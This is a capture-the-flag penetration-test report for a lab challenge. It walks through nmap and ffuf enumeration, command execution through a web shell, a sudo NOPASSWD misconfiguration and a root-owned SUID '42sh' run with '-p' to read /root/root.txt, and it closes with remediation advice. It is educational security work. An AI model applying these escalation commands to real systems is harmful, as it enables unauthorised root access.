# H4ck3rz #2 --- Penetration Test Report

## 1. Challenge information

-   **Challenge:** H4ck3rz #2
-   **Objective:** obtain `root.txt`
-   **Target:** `10.10.0.53`
-   **Environment:** Epitech / Exegol CTF
-   **Severity:** Critical --- privilege escalation to root

------------------------------------------------------------------------

## 2. Methodology

The penetration test followed a standard CTF methodology:

1.  **Network enumeration** with Nmap
2.  **Web enumeration** with FFUF
3.  **Identification of the 42sh web shell**
4.  **Privilege enumeration** with `sudo -l`
5.  **Lateral privilege escalation** from `www-data` to `titouan`
6.  **Local enumeration** of `/home/titouan`
7.  **Identification of a SUID `42sh` owned by root**
8.  **Privilege escalation** using `42sh -p`
9.  **Reading `/root/root.txt`**

### Techniques used

-   Network/service enumeration
-   Web content enumeration
-   Web shell / command execution
-   Sudo privilege enumeration
-   Linux permission enumeration
-   SUID privilege escalation
-   Local privilege escalation
-   Sensitive file access

### Tools used

-   `nmap`
-   `ffuf`
-   `curl`
-   `sudo`
-   `/bin/bash`
-   `ls`
-   `id`
-   `sed`

------------------------------------------------------------------------

# 3. Network enumeration

The first step was to identify the services exposed by the target.

### Command

``` bash
nmap -sC -sV -p- --min-rate 5000 10.10.0.53
```

### Output

``` text
Starting Nmap 7.93 ( https://nmap.org ) at 2026-09-14 14:22 CEST
Nmap scan report for 10.10.0.53
Host is up (0.0016s latency).
Not shown: 65065 filtered tcp ports (no-response), 468 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.68 ((Debian))
|_http-title: my 42sh
| http-robots.txt: 1 disallowed entry
|_/1337_53CR37_l41r
|_http-server-header: Apache/2.4.68 (Debian)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 51.49 seconds
```

### Findings

Two accessible services were identified:

-   **TCP/22 --- SSH**
    -   OpenSSH 10.0p2
-   **TCP/80 --- HTTP**
    -   Apache 2.4.68 on Debian
    -   Page title: `my 42sh`

Nmap also discovered a `robots.txt` entry:

``` text
/1337_53CR37_l41r
```

The web service was therefore the main attack surface.

------------------------------------------------------------------------

# 4. Web enumeration

FFUF was used to discover hidden directories and files.

### Command

``` bash
ffuf -u http://10.10.0.53/FUZZ \
-w /usr/share/seclists/Discovery/Web-Content/common.txt \
-e .php,.txt,.html
```

### Output

``` text
________________________________________________

 :: Method           : GET
 :: URL              : http://10.10.0.53/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/common.txt
 :: Extensions       : .php .txt .html
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200,204,301,302,307,401,403
________________________________________________

.hta                    [Status: 403, Size: 315, Words: 21, Lines: 10]
.hta.php                [Status: 403, Size: 315, Words: 21, Lines: 10]
.htaccess               [Status: 403, Size: 315, Words: 21, Lines: 10]
.htaccess.html          [Status: 403, Size: 315, Words: 21, Lines: 10]
.htaccess.txt           [Status: 403, Size: 315, Words: 21, Lines: 10]
.hta.html               [Status: 403, Size: 315, Words: 21, Lines: 10]
.htaccess.php           [Status: 403, Size: 315, Words: 21, Lines: 10]
.hta.txt                [Status: 403, Size: 315, Words: 21, Lines: 10]
.htpasswd               [Status: 403, Size: 315, Words: 21, Lines: 10]
.htpasswd.php           [Status: 403, Size: 315, Words: 21, Lines: 10]
.htpasswd.html           [Status: 403, Size: 315, Words: 21, Lines: 10]
.htpasswd.txt           [Status: 403, Size: 315, Words: 21, Lines: 10]
assets                  [Status: 301, Size: 349, Words: 21, Lines: 10]
index.html              [Status: 200, Size: 1270, Words: 208, Lines: 50]
index.html              [Status: 200, Size: 1270, Words: 208, Lines: 50]
login.php               [Status: 200, Size: 1310, Words: 173, Lines: 46]
portal.php              [Status: 302, Size: 0, Words: 1, Lines: 1]
robots.txt              [Status: 200, Size: 42, Words: 3, Lines: 3]
robots.txt              [Status: 200, Size: 42, Words: 3, Lines: 3]
server-status           [Status: 403, Size: 315, Words: 21, Lines: 10]
:: Progress: [19000/19000] :: Job [1/1] :: 1357 req/sec :: Duration: [0:00:14] :: Errors: 0 ::
```

### Important discoveries

FFUF identified:

``` text
/assets
/login.php
/portal.php
/robots.txt
```

The most interesting endpoints were:

-   `login.php` --- HTTP 200
-   `portal.php` --- HTTP 302
-   `robots.txt` --- HTTP 200

The application exposed a 42sh command shell. Commands entered through
the web application were executed in the context of the Apache account,
`www-data`.

------------------------------------------------------------------------

# 5. Initial shell privileges

The first privilege check was:

``` bash
whoami
```

The current account was:

``` text
www-data
```

The next step was to determine whether this account had any sudo
permissions.

### Command

``` bash
sudo -l
```

### Output

``` text
Matching Defaults entries for www-data on h4xx0r_pc:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User www-data may run the following commands on h4xx0r_pc:
    (titouan) NOPASSWD: ALL
```

### Finding

This configuration allows `www-data` to execute **any command as
`titouan` without a password**.

This is an excessive sudo permission and provides the first privilege
escalation:

``` text
www-data
   |
   | sudo -u titouan
   v
titouan
```

------------------------------------------------------------------------

# 6. Moving from www-data to titouan

The following command was used:

``` bash
sudo -u titouan /bin/bash -c "id"
```

This executes `id` as `titouan`.

The important result was the identification of the user as `titouan`
(UID 1000).

A shell could then be obtained with:

``` bash
sudo -u titouan /bin/bash
```

------------------------------------------------------------------------

# 7. Local enumeration of /home/titouan

Once `titouan` was available, the home directory was enumerated.

### Command

``` bash
sudo -u titouan /bin/bash -c "ls -la /home/titouan/"
```

### Output

``` text
total 1300
drwx------ 1 titouan titouan    4096 Aug 27 09:35 .
drwxr-xr-x 1 root    root       4096 Aug 27 09:35 ..
-rw-r--r-- 1 titouan titouan     220 May  9 11:07 .bash_logout
-rw-r--r-- 1 titouan titouan    3526 May  9 11:07 .bashrc
-rw-r--r-- 1 titouan titouan     807 May  9 11:07 .profile
-rwsrwsrwt 1 root    root    1298416 Aug 27 09:35 42sh
-r-------- 1 titouan titouan      30 Jul 23 13:42 user.txt
```

The key discovery was:

``` text
-rwsrwsrwt 1 root root 1298416 ... 42sh
```

Therefore the absolute path of the interesting binary is:

``` text
/home/titouan/42sh
```

------------------------------------------------------------------------

# 8. Identification of the SUID vulnerability

The permissions of the file are:

``` text
-rwsrwsrwt
```

The important character is the `s` in:

``` text
-rws
```

This indicates that the **SUID bit is enabled**.

The file is owned by:

``` text
root root
```

Therefore, the `42sh` executable is a **SUID binary owned by root**.

The relevant attack path is consequently:

``` text
www-data
    |
    | sudo -u titouan
    v
titouan
    |
    | execute /home/titouan/42sh
    v
42sh (SUID root)
    |
    v
root privileges
```

This was the critical local privilege escalation mechanism.

------------------------------------------------------------------------

# 9. Preserving SUID privileges with -p

A SUID shell may normally drop elevated privileges as a security
measure.

The `42sh` binary supports the `-p` option, which is used to preserve
privileged execution.

The escalation was tested with:

``` bash
sudo -u titouan /bin/bash -c "/home/titouan/42sh -p -c 'id'"
```

The important indicator in the result is:

``` text
euid=0(root)
```

`euid` means **effective user ID**.

An effective UID of `0` means that the process is running with root
privileges.

Therefore the SUID escalation was confirmed.

------------------------------------------------------------------------

# 10. Reading root.txt

After confirming the root effective UID, the `42sh` shell was used to
execute `sed` directly against the root flag.

### Command

``` bash
sudo -u titouan /bin/bash -c "/home/titouan/42sh -p -c 'sed -n 1,10p /root/root.txt'"
```

### Command breakdown

``` text
sudo -u titouan
```

Executes the command as `titouan`.

``` text
/bin/bash -c
```

Asks Bash to execute the supplied command string.

``` text
/home/titouan/42sh
```

Executes the SUID binary discovered in the `titouan` home directory.

``` text
-p
```

Preserves the privileged execution mode of the shell.

``` text
-c
```

Tells `42sh` to execute the following command.

``` text
sed -n 1,10p /root/root.txt
```

Reads lines 1 through 10 of the root flag file.

Because the `42sh` process has an effective UID of `root`, it can access
`/root/root.txt`.

------------------------------------------------------------------------

# 11. Complete attack chain

The complete exploitation path was:

``` text
                 TARGET
              10.10.0.53
                   |
                   v
             Nmap enumeration
                   |
                   v
          HTTP / 42sh application
                   |
                   v
                www-data
                   |
             sudo -l
                   |
                   v
       www-data -> titouan
       NOPASSWD: ALL
                   |
                   v
          /home/titouan
                   |
                   v
              42sh binary
                   |
             SUID root
                   |
                   v
             42sh -p
                   |
                   v
              euid=0
                 root
                   |
                   v
          /root/root.txt
```

------------------------------------------------------------------------

# 12. Findings and vulnerabilities

## Finding 1 --- Excessive sudo permissions

**Severity:** High

`www-data` was allowed to execute any command as `titouan` without
authentication:

``` text
(titouan) NOPASSWD: ALL
```

This allowed a low-privileged web account to become a local user.

### Recommendation

Restrict sudo permissions to the minimum commands required. Avoid:

``` text
(titouan) NOPASSWD: ALL
```

A specific command allow-list should be used instead.

------------------------------------------------------------------------

## Finding 2 --- Root-owned SUID shell

**Severity:** Critical

The file:

``` text
/home/titouan/42sh
```

was:

``` text
-rwsrwsrwt 1 root root
```

The SUID bit combined with a shell executable allowed the process to
obtain root privileges.

### Recommendation

Remove the SUID bit from the binary:

``` bash
chmod u-s /home/titouan/42sh
```

A shell should not normally be installed as a root-owned SUID
executable.

------------------------------------------------------------------------

# 13. Conclusion

The challenge was solved by chaining two privilege-management
weaknesses.

First, the web account `www-data` was allowed to execute arbitrary
commands as `titouan` through sudo without a password.

Second, the home directory of `titouan` contained a root-owned SUID
`42sh` binary. Executing this binary with the `-p` option preserved the
elevated effective UID and resulted in:

``` text
euid=0(root)
```

This provided root-level access and allowed `/root/root.txt` to be read.

The key lesson is that privilege escalation often comes from **chaining
individually discoverable misconfigurations** rather than finding a
single exploit:

``` text
Web access
→ www-data
→ sudo misconfiguration
→ titouan
→ SUID root shell
→ root
→ root.txt
```

## Evidence / artifacts

Useful evidence for the report includes:

-   Nmap scan output
-   FFUF enumeration output
-   `sudo -l` output
-   `ls -la /home/titouan/` output showing the SUID binary
-   Output of `id` through `42sh -p`
-   Screenshot of the final `root.txt` result
